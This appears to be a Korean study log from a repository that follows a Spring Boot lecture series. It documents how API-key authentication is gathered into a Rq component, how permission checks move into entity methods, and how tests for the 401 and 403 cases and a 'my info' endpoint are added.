**코드 읽기**
- **왜 프록시가 필요한가?** 컨트롤러(싱글톤)는 앱 시작 때 1번 만들어지고, 그때 생성자 주입이 끝납니다. 그 시점엔 요청이 없어 진짜 Rq 를 만들 수 없죠.
  그래서 스프링은 **Rq 를 상속한 가짜(CGLIB 프록시)** 를 넣어두고, 메서드가 호출될 때마다 "지금 요청"의 실제 Rq 를 찾아 넘깁니다.
- **실제 Rq 는 어디에 저장되나?** 현재 요청(`HttpServletRequest`)의 attribute 에. 그래서 요청이 끝나면 같이 사라집니다.
  "현재 요청"은 스프링 MVC 가 요청 처리 중에 `RequestContextHolder`(스레드별 저장소)에 넣어 둡니다.
- **테스트의 함정 (t4)**: `@SpringBootTest` 는 테스트 메서드마다 가짜 요청을 미리 넣어 줍니다(`ServletTestExecutionListener`).
  "요청 밖"을 만들려면 `RequestContextHolder.resetRequestAttributes()` 로 직접 지워야 합니다.
- **요청 밖에서 쓰면 예외** → 앱 시작 시 초기 데이터(`BaseInitData`)나 스케줄러에서는 `Rq` 를 쓸 수 없습니다. `Rq` 는 컨트롤러 전용.

**확인**
- `./gradlew test` — 46개 통과 (RqTest 4개 추가)

## 026 · 인증 로직을 Rq.getActor() 로 모으기

> 변경분: [`025...026`](https://github.com/zoek1211/auth/compare/025...026) · 강의 33~34강

021~024 에서 6곳에 복붙된 인증 코드를 `Rq.getActor()` 하나로 옮깁니다. 컨트롤러는 **한 줄**만 남습니다.

**Before (024) → After (026)**

```java
// Before: 6곳(글 작성·수정·삭제, 댓글 작성·수정·삭제) 모두 이 모양
public RsData<Void> modify(
        @PathVariable int id,
        @RequestBody @Valid PostModifyReqBody reqBody,
        @NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization
) {
    String apiKey = authorization.replace("Bearer ", "");
    Member actor = memberService.findByApiKey(apiKey)
            .orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 apiKey 입니다."));
    ...

// After
public RsData<Void> modify(
        @PathVariable int id,
        @RequestBody @Valid PostModifyReqBody reqBody
) {
    Member actor = rq.getActor();
    ...
```

인증 실패 응답도 세분화됐습니다.

| 상황 | 016~024 | 026 |
|---|---|---|
| 헤더 없음 | 400 · `400-1` `Authorization-NotBlank-...` (019) | **401 · `401-1`** `Authorization 헤더가 존재하지 않습니다.` |
| `Bearer ` 없이 키만 | **201 통과** (replace 의 한계) | **401 · `401-2`** `Authorization 헤더가 Bearer 형식이 아닙니다.` |
| 형식 오류(짧음) | 400 · `400-1` `authorization-Size-...` | 401 · `401-3` (그냥 없는 키) |
| 없는 apiKey | 401 · `401-1` `존재하지 않는 apiKey 입니다.` | 401 · **`401-3`** `API 키가 유효하지 않습니다.` |

**바꾼 점**
- [`Rq`](https://github.com/zoek1211/auth/blob/026/src/main/java/com/back/global/rq/Rq.java) — `MemberService`, `HttpServletRequest` 주입, `getActor()` 추가
- [`ApiV1PostController`](https://github.com/zoek1211/auth/blob/026/src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java),
  [`ApiV1PostCommentController`](https://github.com/zoek1211/auth/blob/026/src/main/java/com/back/domain/post/postComment/controller/ApiV1PostCommentController.java)
  - `@RequestHeader` 파라미터 6개 제거, `MemberService` 의존 → `Rq` 의존
- 테스트 (그 시점 계약으로 수정, 삭제 없음)
  - 글: t11 헤더 없음 401-1, t12 짧은 키 401-3, t13 없는 키 401-3, t14 쿼리스트링 401-1, **t15 `Bearer` 없이 401-2**, t17 수정 헤더 없음 401-1
  - 댓글: t7 없는 키 401-3, t8 `Basic ...` 헤더 401-2
  - (신규) [`GlobalExceptionHandlerTest`](https://github.com/zoek1211/auth/blob/026/src/test/java/com/back/global/globalExceptionHandler/GlobalExceptionHandlerTest.java) — 이제 MockMvc 로는 `MissingRequestHeaderException` 을 일으킬 곳이 없어서 처리기를 직접 호출해 고정
- Postman: 기대값 401-3 / 401-1 로 수정, `작성 - Bearer 아님 (401-2)` 추가 (No Auth + Headers 탭에 키만)

**핵심 코드**

```java
// Rq (026)
@Component
@RequestScope
@RequiredArgsConstructor
public class Rq {
    private final MemberService memberService;
    private final HttpServletRequest req;   // 현재 요청

    public Member getActor() {
        // @RequestHeader 대신 직접 꺼낸다 → 없으면 예외가 아니라 null → 우리가 정한 401-1
        String headerAuthorization = req.getHeader("Authorization");

        if (headerAuthorization == null || headerAuthorization.isBlank())
            throw new ServiceException("401-1", "Authorization 헤더가 존재하지 않습니다.");

        // replace 와 달리 형식을 확인한다
        if (!headerAuthorization.startsWith("Bearer "))
            throw new ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.");

        String apiKey = headerAuthorization.substring("Bearer ".length()).trim();

        return memberService
                .findByApiKey(apiKey)
                .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
    }
}
```

```java
// 컨트롤러 (026)
private final Rq rq;   // 실제로는 프록시 (025)

public RsData<Void> delete(@PathVariable int id) {
    Member actor = rq.getActor();                       // 인증 → 401
    Post post = postService.findById(id).get();
    if (actor.getId() != post.getAuthor().getId())      // 인가 → 403
        throw new ServiceException("403-1", "글 삭제 권한이 없습니다.");
    ...
}
```

**실행 확인 — curl** (헤더 없음 401-1, `Bearer` 없음 401-2, 없는 키 401-3, 정상 201)

![curl: Rq.getActor() 의 401-1, 401-2, 401-3, 정상 201](docs/images/curl-rq-401.png)

**실행 확인 — Postman CLI** (전체 컬렉션: 가입 → 로그인 → 글 작성·수정·삭제 → 댓글 작성·수정·삭제, 실패 0)

![Postman CLI 전체 컬렉션 실행: requests 16, assertions 17, failed 0](docs/images/postman-cli-run-rq.png)

**코드 읽기**
- **34강: Rq 는 무엇을 모으나?** 비즈니스 규칙이 아니라 **컨트롤러 수준의 중복** — "요청에서 무언가를 꺼내는 일"(헤더, 쿠키, 현재 회원 ...).
  그래서 서비스가 아니라 `global/rq` 에 두고, 컨트롤러에서만 씁니다. 인가(작성자 비교)는 각 컨트롤러에 그대로 남았습니다.
- **왜 헤더 누락이 400 → 401 이 됐나?** `@RequestHeader` 를 쓰면 스프링이 파라미터를 만들 때 예외(400)를 던집니다.
  `req.getHeader()` 로 직접 읽으면 `null` 이 오므로 의미에 맞는 401("누군지 모르겠다")로 응답할 수 있습니다.
- **`replace` vs `startsWith` + `substring`**: `replace` 는 접두어가 없어도 실패하지 않고 문자열 **중간**의 `"Bearer "` 까지 지웁니다.
  `startsWith` 로 형식을 확인하고 앞부분만 잘라내야 "형식 오류"를 구분할 수 있습니다 (V2 Part A 의 남은 한계 해결).
- **인증 방식이 바뀌면?** 쿠키·JWT 로 바꿔도 `Rq.getActor()` 한 곳만 고치면 됩니다. 컨트롤러 6곳은 그대로.
- **25강 처리기는 이제 쓸모없나?** 지금 컨트롤러에는 `@RequestHeader` 가 없어서 동작할 일이 없지만,
  나중에 다른 필수 헤더를 받는 API 가 생기면 그대로 RsData 400-1 이 됩니다. 단위 테스트로 남겨 둡니다.

**확인**
- `./gradlew test` — 47개 통과
- 실제 서버 + curl, Postman CLI 두 번 연속 실행 (requests 16 · assertions 17 · failed 0)

## 027 · 정리: V2 Part B 강의 코드와 다른 점

> 변경분: [`026...027`](https://github.com/zoek1211/auth/compare/026...027)

강사 저장소 [`033`](https://github.com/jhs512/p-14181-2/tree/033) 과 이 저장소 [`026`](https://github.com/zoek1211/auth/tree/026) 을 주석을 빼고 비교했습니다.
**`Rq`, 글·댓글 컨트롤러, 25강 처리기는 거의 같습니다.** URL, 헤더 처리, resultCode, msg 가 일치하고, 다른 곳은 아래 표가 전부입니다.

> 태그 번호 주의: 이 저장소의 태그(`019`~`027`)는 **커밋 일련번호**, 강사 태그(`025`~`033`)는 **강의 번호**입니다. 이름이 겹쳐도 서로 다른 시점이에요.

| 구분 | 강사 코드 (`025`~`033`) | 이 저장소 (`019`~`026`) |
|---|---|---|
| 글 삭제 403 msg | `"글 수정 권한이 없습니다."` (복붙 실수, 강사도 36강에서 수정) | **`"글 삭제 권한이 없습니다."`** (resultCode `403-1` 은 같음) |
| 댓글 컨트롤러 `@Validated` | 없음 → 29~30강의 헤더 `@NotBlank @Size` 가 동작 안 함 | 있음 → 023~024 에서 헤더 형식 오류 400-1 (33강 이후 영향 없음) |
| 31~32강 | `System.out.println(rq)` 추가 후 제거 (커밋 2개) | 한 커밋(`025`) + **`RqTest`** 로 프록시·스코프 동작을 테스트로 고정 |
| `Rq.getActor` 마지막 | `Member member = ...; return member;` | 바로 `return` (동작 같음) |
| 인가 테스트 | 성공 케이스에 헤더 추가 | + 남의 글·댓글 수정·삭제 403-1 **+ DB 불변 확인**, 글 작성자가 남의 댓글 삭제 403(정책 고정) |
| 인증 테스트 | 없음 | 401-1 / 401-2(`Bearer` 없음, `Basic`) / 401-3, 쿼리스트링 401-1, 댓글 작성자 = user3 |
| 25강 처리기 테스트 | 없음 | 019 에서 MockMvc, 026 이후 `GlobalExceptionHandlerTest` 단위 테스트 (컨트롤러에 `@RequestHeader` 가 없어진 뒤에도 고정) |
| Postman (26강) | GUI 에서 콜렉션 수준 인증 설정 | 컬렉션 JSON 에 콜렉션 `auth` + `회원` 폴더 No Auth, 수정·삭제·댓글 요청과 403 케이스 추가, **반복 실행해도 같은 결과**(`lastPostId`, `lastCommentId`) |
| 주석 | 거의 없음 | 강의 번호와 이유(인증/인가, id 비교, 프록시)를 담은 공부용 주석 |

**계획 체크**: [`tasks/plan-v2.md`](tasks/plan-v2.md) Part B 모두 완료 (push 는 요청 시)

**테스트 수 변화**: 34 (016) → 34 (019) → 36 (021) → 37 (022) → 40 (023) → 42 (024) → 46 (025) → **47 (026)**

**범위 밖 (후속 강의)**: `Rq` 의 `@RequestScope` 제거(35강), 권한 체크를 엔티티 메서드로 이동·삭제 403-2(36강~),
없는 글/댓글 id 의 응답 개선, 비밀번호 암호화, 쿠키·JWT·Spring Security

## 029 · Rq 를 싱글톤으로 (@RequestScope 제거)

> 변경분: [`028...029`](https://github.com/zoek1211/auth/compare/028...029) · 강의 34~35강 · V3 시작 ([`SPEC-V3.md`](https://github.com/zoek1211/auth/blob/028/SPEC-V3.md), [`tasks/plan-v3.md`](https://github.com/zoek1211/auth/blob/028/tasks/plan-v3.md))

025 에서 "요청마다 Rq 를 새로 만든다"(`@RequestScope`)고 했는데, 지금 `Rq` 의 필드는 `memberService` 와 `req` 뿐입니다.
요청마다 달라지는 값을 **필드에 저장하지 않으니** 요청마다 새로 만들 이유가 없습니다. (35강)

**그럼 `req` 는 어떻게 요청마다 달라지나?** — 싱글톤 빈에 주입되는 `HttpServletRequest` 자체가 프록시이기 때문입니다.

| | 025~028 (`@RequestScope`) | 029~ (싱글톤) |
|---|---|---|
| 컨트롤러에 주입되는 `rq` | **Rq 프록시** (CGLIB) | 진짜 `Rq` 1개 |
| `Rq` 객체 수 | 요청마다 1개 생성·소멸 | 앱 전체에 1개 |
| `rq.req` | (요청마다 새 Rq 라 그 요청) | **HttpServletRequest 프록시** (JDK 동적 프록시) |
| 요청 밖에서 `rq.getActor()` | `ScopeNotActiveException` | `IllegalStateException` (연결할 요청 없음) |

프록시가 **Rq 바깥**에 있느냐 **Rq 안쪽(`req`)** 에 있느냐의 차이일 뿐, "호출 순간의 현재 요청으로 연결"하는 원리는 같습니다.

**바꾼 점**
- [`Rq`](https://github.com/zoek1211/auth/blob/029/src/main/java/com/back/global/rq/Rq.java) — `@RequestScope` 제거, Javadoc 에 "왜 싱글톤이어도 되나 / 언제 다시 @RequestScope 가 필요한가"
- [`RqTest`](https://github.com/zoek1211/auth/blob/029/src/test/java/com/back/global/rq/RqTest.java) — 같은 4개 테스트를 35강 계약으로 수정 (삭제 없음)
  - t1 `rq` 는 프록시 아님, 대신 `rq.req` 가 프록시 / t2 요청이 달라도 Rq 는 같은 객체 / **t3 요청 1·2·1 을 번갈아도 getActor() 가 섞이지 않음** / t4 요청 밖 → `IllegalStateException`

**핵심 코드**

```java
// Rq (029)
@Component            // 기본 스코프 = 싱글톤 (35강에서 @RequestScope 제거)
@RequiredArgsConstructor
public class Rq {
    private final MemberService memberService;
    // 싱글톤에 주입되는 것은 "현재 요청으로 연결해 주는" 프록시.
    // 그래서 Rq 가 앱 전체에 1개여도 req.getHeader(...) 는 호출 시점의 요청을 읽는다.
    private final HttpServletRequest req;
    ...
}
```

```java
// RqTest.t3 (029) — 서버 스레드가 요청 1, 2, 1 을 차례로 맡는 상황
RequestContextHolder.setRequestAttributes(request1);   // Authorization: Bearer <user1 키>
assertThat(rq.getActor().getUsername()).isEqualTo("user1");

RequestContextHolder.setRequestAttributes(request2);   // Authorization: Bearer <user2 키>
assertThat(rq.getActor().getUsername()).isEqualTo("user2");

RequestContextHolder.setRequestAttributes(request1);
assertThat(rq.getActor().getUsername()).isEqualTo("user1");   // 같은 rq 인데 결과가 요청을 따라간다
```

**싱글톤 Rq + req 프록시 흐름** (35강, 강의의 "호텔 직원과 마법의 카드키")

```mermaid
sequenceDiagram
    participant A as 요청 A
    participant B as 요청 B
    participant Rq as Rq (싱글톤 1개)
    participant P as req 프록시 (마법의 카드키)
    participant RA as HttpServletRequest A
    participant RB as HttpServletRequest B
    A->>Rq: getActor()
    Rq->>P: req.getHeader("Authorization")
    P->>RA: 지금 스레드의 요청 = A
    RA-->>Rq: A 의 헤더
    B->>Rq: getActor()
    Rq->>P: req.getHeader("Authorization")
    P->>RB: 지금 스레드의 요청 = B
    RB-->>Rq: B 의 헤더
```

**실행 확인**

![RqTest 4개 통과: rq 는 실제 객체이고 req 가 프록시, 싱글톤, 요청을 번갈아도 섞이지 않음, 요청 밖 예외](docs/images/rqtest-singleton.png)

**코드 읽기**
- **누가 req 프록시를 만드나?** 웹 애플리케이션 컨텍스트가 뜰 때 `WebApplicationContextUtils` 가 "`ServletRequest` 타입을 주입해 달라고 하면 *현재 요청*을 찾아 주는 ObjectFactory" 를 등록합니다.
  싱글톤에 주입할 때는 그 ObjectFactory 를 감싼 **JDK 동적 프록시**를 넣습니다. (`HttpServletRequest` 는 인터페이스라 CGLIB 이 아니라 JDK 프록시) → t1 의 `Proxy.isProxyClass(...)`
- **현재 요청은 어디서 찾나?** 025 와 같은 `RequestContextHolder`(스레드별 저장소). 스프링 MVC 가 요청을 처리하는 동안 넣어 두고, 응답 후 지웁니다.
  그래서 요청 밖(t4)에서는 "No thread-bound request found" 예외가 납니다.
- **싱글톤 Rq 의 규칙**: 요청별 값을 필드에 두지 않는다. 예를 들어 `getActor()` 결과를 `private Member actor;` 에 캐시하면 요청 A 의 회원이 요청 B 에 보입니다.
  그런 필드가 필요해지면 그때 다시 `@RequestScope`. (35강 노트: "request 를 읽기만 함 → 싱글톤 가능, 요청별 값을 필드에 저장함 → @RequestScope 권장")
- **34강**: Rq 는 컨트롤러 수준의 중복(요청에서 꺼내기)을 모으는 곳 → 서비스가 아니라 `global/rq`. (이 원칙은 그대로)

**확인**
- `./gradlew test` — 47개 통과 (RqTest 4개를 새 계약으로 수정)

## 030 · 권한 체크를 엔티티로 (삭제는 403-2)

> 변경분: [`029...030`](https://github.com/zoek1211/auth/compare/029...030) · 강의 36강

021~024 에서 글·댓글 컨트롤러 4곳에 `if (actor.getId() != xxx.getAuthor().getId()) throw ...` 가 들어갔습니다.
인증(누구냐)은 026 에서 `Rq` 로 모았지만, **인가(해도 되냐)** 는 아직 컨트롤러에 흩어져 있습니다.

"이 회원이 이 글을 수정할 수 있나?"는 **글의 규칙**입니다. 글이 가장 잘 압니다. → 엔티티 메서드로 옮깁니다.

| 구분 | 질문 | 담당 (V3) |
|---|---|---|
| 인증 (Authentication) | 너 누구야? (신분증이 위조되지 않았나) | `Rq.getActor()` → 401 |
| 인가 (Authorization) | 너 이거 할 수 있어? | `post.checkActorCanModify(actor)` → 403 |

**바꾼 점**
- [`Post`](https://github.com/zoek1211/auth/blob/030/src/main/java/com/back/domain/post/post/entity/Post.java), [`PostComment`](https://github.com/zoek1211/auth/blob/030/src/main/java/com/back/domain/post/postComment/entity/PostComment.java) — `checkActorCanModify(actor)` → `403-1`, `checkActorCanDelete(actor)` → **`403-2`**
- [`ApiV1PostController`](https://github.com/zoek1211/auth/blob/030/src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java), [`ApiV1PostCommentController`](https://github.com/zoek1211/auth/blob/030/src/main/java/com/back/domain/post/postComment/controller/ApiV1PostCommentController.java) — 비교 코드 4곳 → 엔티티 메서드 호출 한 줄, `ServiceException` import 제거
- 테스트
  - 글 t18, 댓글 t10: 삭제 403 기대값 `403-1` → `403-2` (그 시점 계약으로 수정)
  - [`PostTest`](https://github.com/zoek1211/auth/blob/030/src/test/java/com/back/domain/post/post/entity/PostTest.java), [`PostCommentTest`](https://github.com/zoek1211/auth/blob/030/src/test/java/com/back/domain/post/postComment/entity/PostCommentTest.java) (신규, 강의에 없음) — **스프링 없이** `new` 로 만든 엔티티로 권한 규칙 테스트
- Postman: `삭제 - 남의 글/댓글 (403)` 의 기대값 `403-2`

**핵심 코드**

```diff
  // ApiV1PostController.modify (029 → 030)
  Member actor = rq.getActor();                  // ① 인증 → 401
  Post post = postService.findById(id).get();

- if (actor.getId() != post.getAuthor().getId())
-     throw new ServiceException("403-1", "글 수정 권한이 없습니다.");
+ post.checkActorCanModify(actor);             // ② 인가 → 403. 판단은 글이 한다
```

```java
// Post (030)
public void checkActorCanModify(Member actor) {
    // author 는 LAZY → Hibernate 프록시일 수 있어 객체 비교 대신 id 비교. (27강)
    if (author.getId() != actor.getId())
        throw new ServiceException("403-1", "글 수정 권한이 없습니다.");
}

public void checkActorCanDelete(Member actor) {
    if (author.getId() != actor.getId())
        throw new ServiceException("403-2", "글 삭제 권한이 없습니다.");   // 뒷자리 2 = 삭제
}
```

```java
// PostTest (030) — @SpringBootTest 가 아니다. DB·MockMvc 없이 규칙만 확인
private final Member author = memberOf(1, "user1");     // id 는 리플렉션으로 (JPA 가 채우는 값)
private final Member other  = memberOf(2, "user2");
private final Post post = new Post(author, "제목", "내용");

assertThatThrownBy(() -> post.checkActorCanDelete(other))
        .isInstanceOf(ServiceException.class)
        .hasMessageStartingWith("403-2");
```

**실행 확인** — bootRun + curl (user1 의 apiKey, 3번 글·1번 글의 3번 댓글 작성자 = user2)

![curl: 남의 글 수정 403-1, 남의 글 삭제 403-2, 남의 댓글 삭제 403-2](docs/images/curl-403-2.png)

**코드 읽기**
- **비즈니스 로직을 담을 수 있는 곳 = 서비스, 엔티티** (36강). 권한 규칙은 글 하나의 상태(작성자)만 보면 되므로 엔티티가 자연스럽습니다.
  여러 엔티티·리포지터리가 필요한 규칙이었다면 서비스가 맞았을 겁니다.
- **수정과 삭제를 왜 굳이 두 메서드로?** 지금은 규칙이 같지만, "관리자는 삭제만 가능" 같은 요구가 생기면 한쪽만 바뀝니다.
  resultCode 도 `403-1`/`403-2` 로 나눠 클라이언트가 구분할 수 있게 합니다. (V2 의 "글 삭제에도 403-1"은 강사 코드에서 복붙 실수로 메시지까지 "수정"이었는데, 36강에서 함께 정리됩니다)
- **엔티티가 `ServiceException`(global 패키지)을 알아도 되나?** 강의는 그렇게 합니다. 엔티티가 HTTP 를 아는 건 아니고 "resultCode 를 가진 실패"를 던질 뿐이라
  GlobalExceptionHandler 가 403 으로 바꿔 줍니다.
- **단위 테스트가 쉬워졌다**: 컨트롤러에 있을 때는 MockMvc + DB + 로그인 키가 있어야 규칙을 확인할 수 있었습니다. 이제 `new Post(...)` 로 끝.
  `BaseEntity.id` 에 setter 가 없어서 테스트에서만 `ReflectionTestUtils.setField` 로 넣습니다.

**확인**
- `./gradlew test` — 52개 통과 (PostTest 3 + PostCommentTest 2 추가)
- Postman CLI — requests 16 · assertions 17 · failed 0

## 031 · 401-1 "로그인 후 이용해주세요."

> 변경분: [`030...031`](https://github.com/zoek1211/auth/compare/030...031) · 강의 37강

인증 정보가 없을 때의 메시지를 **구현 용어**에서 **사용자 안내**로 바꿉니다.

| | resultCode | msg |
|---|---|---|
| 026~030 (33강) | `401-1` | `Authorization 헤더가 존재하지 않습니다.` |
| 031~ (37강) | `401-1` | `로그인 후 이용해주세요.` |

클라이언트(사용자)가 알아야 할 것은 "헤더"가 아니라 "로그인하라"는 것입니다.
그리고 051(51강)부터는 헤더가 없어도 **쿠키**로 인증할 수 있으므로 "헤더가 없다"는 말은 더 이상 정확하지도 않습니다.

**바꾼 점**
- [`Rq.getActor`](https://github.com/zoek1211/auth/blob/031/src/main/java/com/back/global/rq/Rq.java) — 401-1 메시지
- [`ApiV1PostControllerTest`](https://github.com/zoek1211/auth/blob/031/src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java) — t11(글 작성) 메시지 기대값 변경, t14(쿼리스트링)·t17(글 수정)에도 메시지 검증 추가

**핵심 코드**

```java
// Rq.getActor (031)
// 37강: 33강의 "Authorization 헤더가 존재하지 않습니다." → 사용자 관점 메시지로.
if (headerAuthorization == null || headerAuthorization.isBlank())
    throw new ServiceException("401-1", "로그인 후 이용해주세요.");
```

**실행 확인**

![curl: 인증 정보 없이 글 작성 → 401-1 로그인 후 이용해주세요.](docs/images/curl-401-1-login.png)

**코드 읽기**
- **37강의 요점은 메시지보다 "테스트를 꼼꼼하게"** 입니다.
  `@Valid`·`@NotBlank` 같은 유효성 검사는 프레임워크가 해 주니 버그 확률이 낮지만, 권한 체크는 개발자가 손으로 짜는 코드라 실수하기 쉽습니다.
  → 032·033 에서 "인증이 필요한 요청 × (401, 403)" 표를 만들어 빈 칸을 테스트로 채웁니다.
- 메시지는 바뀌었지만 resultCode(`401-1`)는 그대로입니다. 클라이언트 코드가 분기할 때는 msg 가 아니라 resultCode 를 봐야 하는 이유.

**확인**
- `./gradlew test` — 52개 통과

## 032 · 글 권한 메시지에 글 번호 + 글 인증·인가 테스트 보강

> 변경분: [`031...032`](https://github.com/zoek1211/auth/compare/031...032) · 강의 38강

37강의 교훈("권한 체크는 사람이 짜므로 꼼꼼하게 테스트")을 글 API 에 적용합니다.
먼저 **인증이 필요한 요청 × 실패 유형** 표를 그리고, 빈 칸을 테스트로 채웁니다.

| | 401-1 인증 없음 | 401-2 형식 | 401-3 없는 키 | 403 남의 글 |
|---|---|---|---|---|
| 글 작성 | t11 | t15 | t12, t13 | - |
| 글 수정 | t17 | (Rq 공통) | **t20 (신규)** | t16 |
| 글 삭제 | **t19 (신규)** | (Rq 공통) | **t21 (신규)** | t18 |

그리고 403 메시지에 **글 번호**를 넣습니다. (`글 수정 권한이 없습니다.` → `1번 글 수정 권한이 없습니다.`)

**바꾼 점**
- [`Post`](https://github.com/zoek1211/auth/blob/032/src/main/java/com/back/domain/post/post/entity/Post.java) — `checkActorCanModify/Delete` 메시지에 `getId()`
- [`ApiV1PostControllerTest`](https://github.com/zoek1211/auth/blob/032/src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java)
  - t16·t18 메시지 기대값 `"%d번 글 ... 권한이 없습니다.".formatted(id)` (강사 038-2·038-3 의 "without permission")
  - t19 글 삭제 인증 없음 401-1 / t20 글 수정 없는 키 401-3 / t21 글 삭제 없는 키 401-3 — 모두 **DB 불변**까지 확인

**핵심 코드**

```java
// Post (032)
public void checkActorCanModify(Member actor) {
    if (author.getId() != actor.getId())
        // 38강: 메시지에 글 번호 → 어느 글이 거부됐는지 바로 보인다.
        throw new ServiceException("403-1", "%d번 글 수정 권한이 없습니다.".formatted(getId()));
}
```

```java
// ApiV1PostControllerTest.t19 (032) — 인증 없이 삭제 → 401-1, 그리고 글이 남아 있는지까지
mvc.perform(delete("/api/v1/posts/" + id))
        .andExpect(status().isUnauthorized())
        .andExpect(jsonPath("$.resultCode").value("401-1"))
        .andExpect(jsonPath("$.msg").value("로그인 후 이용해주세요."));

assertThat(postService.findById(id)).isPresent();
```

**실행 확인**

![글 API 인증·인가 테스트 10개 통과](docs/images/test-post-auth.png)

**코드 읽기**
- **왜 401-2 는 요청마다 확인하지 않나?** "Bearer 형식인가"는 `Rq.getActor()` **한 곳**에서 판단합니다. 작성에서 한 번 확인하면 수정·삭제도 같은 코드를 탑니다.
  반대로 "이 컨트롤러가 `rq.getActor()` 를 부르는가"는 **요청마다 다른 코드**라 401-1/401-3 은 각각 확인합니다. (누가 삭제에서 인증 호출을 빼먹으면 t19 가 잡는다)
- **응답만 보지 않고 DB 도 본다**: 403/401 이 나와도 권한 체크 **전에** 수정·삭제가 일어났다면 사고입니다. 그래서 테스트마다 `findById` 로 그대로인지 확인합니다.
- 강사 테스트는 `user3` 로 1번 글을 건드립니다. 이 저장소는 V2 에서 이미 `user2` 로 같은 상황(t16·t18)을 만들었으므로 그 테스트를 새 계약으로 고쳤습니다.

**확인**
- `./gradlew test` — 55개 통과 (글 테스트 3개 추가)

## 033 · 댓글 권한 메시지에 댓글 번호 + 댓글 인증·인가 테스트 보강

> 변경분: [`032...033`](https://github.com/zoek1211/auth/compare/032...033) · 강의 39강

032 와 같은 작업을 댓글 API 에 합니다. 이번에는 빈 칸이 더 많았습니다.

| | 401-1 인증 없음 | 401-2 형식 | 401-3 없는 키 | 403 남의 댓글 |
|---|---|---|---|---|
| 댓글 작성 | **t11 (신규)** | t8 | t7 | - |
| 댓글 수정 | **t12 (신규)** | (Rq 공통) | **t14 (신규)** | t9 |
| 댓글 삭제 | **t13 (신규)** | (Rq 공통) | **t15 (신규)** | t10 |

**바꾼 점**
- [`PostComment`](https://github.com/zoek1211/auth/blob/033/src/main/java/com/back/domain/post/postComment/entity/PostComment.java) — `"%d번 댓글 수정/삭제 권한이 없습니다.".formatted(getId())`
- [`ApiV1PostCommentControllerTest`](https://github.com/zoek1211/auth/blob/033/src/test/java/com/back/domain/post/postComment/controller/ApiV1PostCommentControllerTest.java)
  - t9·t10 메시지 기대값에 댓글 번호 (강사 039·039-2 의 "without permission")
  - t11~t13 작성·수정·삭제 인증 없음 401-1 / t14·t15 수정·삭제 없는 키 401-3 — 모두 DB 불변 확인

**핵심 코드**

```java
// PostComment (033)
public void checkActorCanDelete(Member actor) {
    if (author.getId() != actor.getId())
        throw new ServiceException("403-2", "%d번 댓글 삭제 권한이 없습니다.".formatted(getId()));
}
```

**실행 확인** — bootRun + curl: 글·댓글 403 메시지에 대상 번호

![curl: 3번 글 수정 403-1, 3번 글 삭제 403-2, 3번 댓글 수정 403-1, 3번 댓글 삭제 403-2](docs/images/curl-403-numbered.png)

![댓글 API 인증·인가 테스트 9개 통과](docs/images/test-comment-auth.png)

**코드 읽기**
- **댓글 URL 에는 번호가 두 개** (`/posts/1/comments/3`). 메시지의 번호는 **댓글 번호**(3)입니다. 권한을 판단한 주체가 댓글 엔티티이기 때문.
- **t11 이 잡는 실수**: V2 의 023(29강) 전까지 댓글 작성자는 `user1` 고정이었습니다. 그 시절로 돌아가 `rq.getActor()` 호출이 빠지면 인증 없이도 댓글이 써집니다. 이제 테스트가 막습니다.
- 이것으로 V3 Part A 의 권한 테스트 표가 모두 채워졌습니다. (글 10개 + 댓글 9개 인증·인가 테스트)

**확인**
- `./gradlew test` — 60개 통과 (댓글 테스트 5개 추가)

## 034 · 내 정보 API (GET /api/v1/members/me)

> 변경분: [`033...034`](https://github.com/zoek1211/auth/compare/033...034) · 강의 40강

클라이언트(웹 화면)는 "지금 로그인한 사람이 누구인지" 알아야 합니다. 화면 상단의 "유저1님", 로그인/로그아웃 버튼 전환 등.
apiKey 만 들고 있는 클라이언트가 그 주인을 물어볼 API 를 만듭니다. 인증은 이미 `Rq.getActor()` 가 다 해 주므로 거의 한 줄입니다.

| 상황 | HTTP | resultCode | msg | data |
|---|---|---|---|---|
| 성공 | 200 | `200-1` | `{name}님의 정보입니다.` | `MemberDto` (id, createDate, modifyDate, name) |
| 인증 정보 없음 | 401 | `401-1` | `로그인 후 이용해주세요.` | null |

**바꾼 점**
- [`ApiV1MemberController`](https://github.com/zoek1211/auth/blob/034/src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java) — `Rq` 주입, `me()` 추가
- [`ApiV1MemberControllerTest`](https://github.com/zoek1211/auth/blob/034/src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java) — t8 내 정보 성공(+ apiKey·username 미노출), t9 인증 없음 401-1
- Postman `회원` 폴더: `내 정보`(요청 수준 Bearer), `내 정보 - 인증 없음 (401-1)`(폴더 No Auth 상속)
  - 032 에서 깨진 `삭제 - 남의 글 (403)` 의 메시지 기대값도 `3번 글 삭제 권한이 없습니다.` 로 수정 (032 커밋 때 Postman 을 돌리지 않아 놓쳤던 것)

**핵심 코드**

```java
// ApiV1MemberController.me (034)
@GetMapping("/me")
@Transactional(readOnly = true)
@Operation(summary = "내 정보")
public RsData<MemberDto> me() {
    Member actor = rq.getActor();      // 인증은 글·댓글 API 와 똑같이 → 실패하면 401-1/2/3

    return new RsData<>(
            "200-1",
            "%s님의 정보입니다.".formatted(actor.getName()),
            new MemberDto(actor)       // 로그인 응답과 달리 apiKey 는 다시 주지 않는다
    );
}
```

**실행 확인**

![curl: 내 정보 200-1, 인증 없이 401-1](docs/images/curl-me.png)

![Postman CLI 회원 폴더: 가입, 로그인, 내 정보 200, 내 정보 인증 없음 401 — requests 18 · assertions 19 · failed 0](docs/images/postman-cli-me.png)

**코드 읽기**
- **왜 `/members/{id}` 가 아니라 `/members/me` 인가?** 클라이언트는 자기 id 를 모를 수 있고(가진 건 apiKey 뿐), 남의 id 를 넣어 보는 시도도 막을 필요가 없어집니다. "누구"는 인증 정보가 정합니다.
- **`Rq` 를 회원 컨트롤러에서도 쓴다**: 033 까지는 글·댓글 컨트롤러만 썼습니다. 인증 로직을 `Rq` 한 곳에 모아 둔 덕분에 새 API 는 `rq.getActor()` 한 줄로 같은 401 규칙을 따릅니다.
  그리고 51강에서 쿠키 인증이 추가되면 `me` 도 **코드 수정 없이** 쿠키로 동작하게 됩니다.
